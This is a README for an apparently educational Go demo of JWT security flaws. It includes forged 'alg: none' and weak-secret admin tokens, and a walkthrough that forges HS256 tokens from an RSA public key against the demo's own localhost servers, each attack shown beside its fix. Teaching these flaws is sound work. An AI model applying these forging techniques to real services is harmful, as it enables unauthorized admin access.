# JWT Security Demo

A tiny Go demo that shows how JWTs work, how weak checks let a normal user become admin, and how to fix them.

Two demo users exist:

| Username | Password env | Role |
| --- | --- | --- |
| `student` | `DEMO_PASSWORD` | `user` |
| `admin` | `ADMIN_PASSWORD` | `admin` |

## Dependencies

- Go 1.27+ (project `go.mod` uses Go 1.27.4)
- `github.com/golang-jwt/jwt/v5 v5.3.0` (installed via `go mod download`)
- Python 3 (standard library only, for `forge_confusion.py`)
- `curl` or a browser for the demo

## Installation / Setup

```sh
git clone git@github.com:MySlongVeryLong/Cryptography_final_project.git
cd Cryptography_final_project
go mod download
go test ./...
```

## Usage

Run each server from the repository root. The `env` form works in fish, bash, and zsh:

```sh
# Secure mode on http://localhost:8080
env DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass JWT_SECRET=demo-only-secret-at-least-32-bytes-long ADDR=:8080 go run ./cmd/server

# Vulnerable mode on http://localhost:8081
env MODE=vulnerable DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass ADDR=:8081 go run ./cmd/server

# Algorithm-confusion mode on http://localhost:8082
env MODE=confusion DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass ADDR=:8082 go run ./cmd/server
```

## Demo on the web

1. Open both URLs.
2. In each tab log in as `student` / `demo`.
3. Click **Get profile** → `{"username":"student","role":"user"}`.
4. Click **Admin panel** → `403 forbidden`.
5. In the vulnerable tab, open the browser console and run this forged `alg: none` token with `role: admin`:

```js
token = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InN0dWRlbnQiLCJyb2xlIjoiYWRtaW4ifQ.";
document.getElementById("profileBtn").click();
```

6. Click **Get profile** in the vulnerable tab → `{"username":"student","role":"admin"}`.
7. Click **Admin panel** in the vulnerable tab → `200 {"message":"admin panel","username":"student"}`.
8. Repeat steps 5–7 in the secure tab → `401 unauthorized`.

Weak-secret version of the same forged token (signed with `secret`, also expired):

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InN0dWRlbnQiLCJyb2xlIjoiYWRtaW4ifQ.vL3Wqrg8L7-IxHOUB2pmhhpvBP1sDyM2yhcgdOWiHZs
```

## Algorithm confusion (RS256 → HS256)

Confusion mode signs tokens with an RSA private key (`RS256`) and publishes the
matching public key at `GET /api/pubkey`.

The bug: the verifier trusts the token's `alg` header. If an attacker changes
it to `HS256`, the verifier uses the RSA public key as the HMAC secret. The
attacker has that public key, so they can forge an `admin` token without the
private key.

- Vulnerable verifier: `ValidateConfusable` in `internal/token/algconfusion.go`.
- Fix: `ValidateRS256Strict` pins the algorithm to `RS256`.
- Tests: `go test ./internal/token/ -run AlgConfusion -v`.

Manual flow against `MODE=confusion`:

1. Log in as `student` / `demo` and confirm `/api/admin` returns `403`.
2. Fetch the public key: `curl -s localhost:8082/api/pubkey -o public.pem`.
3. Forge an HS256 token with `role: admin` signed using `public.pem`:
   ```fish
   set FORGED (python3 forge_confusion.py public.pem)
   ```
   Bash/zsh: `FORGED=$(python3 forge_confusion.py public.pem)`
4. Send it to `/api/admin` → `200 admin panel`:
   ```fish
   curl -s localhost:8082/api/admin -H "Authorization: Bearer $FORGED"
   ```

See `demo.md` for the full walkthrough and `docs/report.md` for the project report.

The same forged token sent to secure mode returns `401`.

## Run tests

```sh
go test ./... -v
```

The attack tests prove vulnerable mode accepts forged admin tokens, confusion
mode accepts HS256 tokens signed with the RSA public key, and secure mode
rejects forged roles, `alg: none`, expired tokens, modified signatures, and
wrong secrets.
